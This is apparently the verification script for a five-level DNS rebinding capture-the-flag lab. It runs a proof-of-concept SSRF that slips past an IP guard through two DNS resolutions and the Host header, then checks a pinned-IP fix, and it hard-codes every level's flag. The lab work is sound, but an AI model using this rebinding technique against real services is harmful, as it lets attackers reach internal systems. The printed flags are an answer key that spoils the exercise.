#!/usr/bin/env python3
"""一键验证五关。每关前 reset DNS 计数，避免串关。

用法：
    python3 poc/verify.py

全部通过时打印 5 个 flag。任何一关失败会抛 AssertionError 并退出非零。
"""

import sys

from _util import dns_query, get, show

EXPECTED = {
    "l1": "FLAG{dns_l1_txt_ttl0_2026}",
    "l2": "FLAG{dns_l2_guard_block_2026}",
    "l3": "FLAG{dns_l3_toctou_ssrf_2026}",
    "l4": "FLAG{dns_l4_same_origin_2026}",
    "l5": "FLAG{dns_l5_pinned_fix_2026}",
}


def claim(key: str, got: str):
    want = EXPECTED[key]
    if got != want:
        raise AssertionError(f"{key}: expected {want!r}, got {got!r}")
    print(f"\n[PASS] {key}: {got}")


def main():
    print("DNS rebinding lab — 5 levels")

    # L1: TXT 记录。TXT 查询不消耗 A 计数。
    ans = dns_query("rebind.lab", qtype=16)
    show("L1 TXT lookup", ans)
    claim("l1", ans["rdata"])

    # L2: 守卫拒绝直接给内网地址（不查 DNS，gethostbyname 对 IP 字面量直接返回）
    get("/reset")
    status, body = get("/fetch", url="http://127.0.0.1:19501/flag_l3")
    show("L2 guard blocks literal private IP", {"status": status, **body})
    assert status == 403, f"L2 expected 403, got {status}"
    claim("l2", body["hint"])

    # L3: 第一次解析公网通过检查，第二次解析切内网拿到 flag。
    # 注意：这里绝不能先手工 dns_query("rebind.lab") 做预检 —— 那会消耗掉
    # 第一次 A 查询，守卫拿到的就是内网 IP 直接 403（假阴性）。用控制口读计数。
    get("/reset")
    _, before = get("/state")
    status, body = get("/fetch", url="http://rebind.lab:19501/flag_l3")
    show("L3 rebinding through guard", {"status": status, **body})
    _, after = get("/state")
    show("L3 DNS query count (proves two resolutions)", {"before": before, "after": after})
    assert status == 200, f"L3 expected 200, got {status}: {body}"
    assert body["checked_ip"] == "1.1.1.1", "guard should have checked the public IP"
    assert after.get("rebind.lab", 0) == 2, f"expected 2 A lookups, state={after}"
    claim("l3", body["body"].strip().split('"flag": "')[1].split('"')[0])

    # L4: 第二次解析到内网，且 Host 头保留 rebind.lab → 过同源校验
    get("/reset")
    status, body = get("/fetch", url="http://rebind.lab:19501/flag_l4")
    show("L4 same-origin via Host header", {"status": status, **body})
    assert status == 200, f"L4 expected 200, got {status}: {body}"
    assert "rebind.lab" in body.get("host_header", ""), "Host header must stay rebind.lab"
    claim("l4", body["body"].strip().split('"flag": "')[1].split('"')[0])

    # L5: 修复版 pin IP —— 检查用哪个 IP 就连哪个 IP，重绑定失效
    get("/reset")
    status, body = get("/fetch_safe", url="http://rebind.lab:19501/flag_l4")
    show("L5 pinned-IP fix", {"status": status, **body})
    assert status == 502, f"L5 expected 502 (cannot reach pinned public IP), got {status}"
    assert body.get("checked_ip") == "1.1.1.1", "fix must reuse the checked IP"
    claim("l5", body["fix_proof"])

    print("\n=== ALL 5 LEVELS PASS ===")
    return 0


if __name__ == "__main__":
    sys.exit(main())
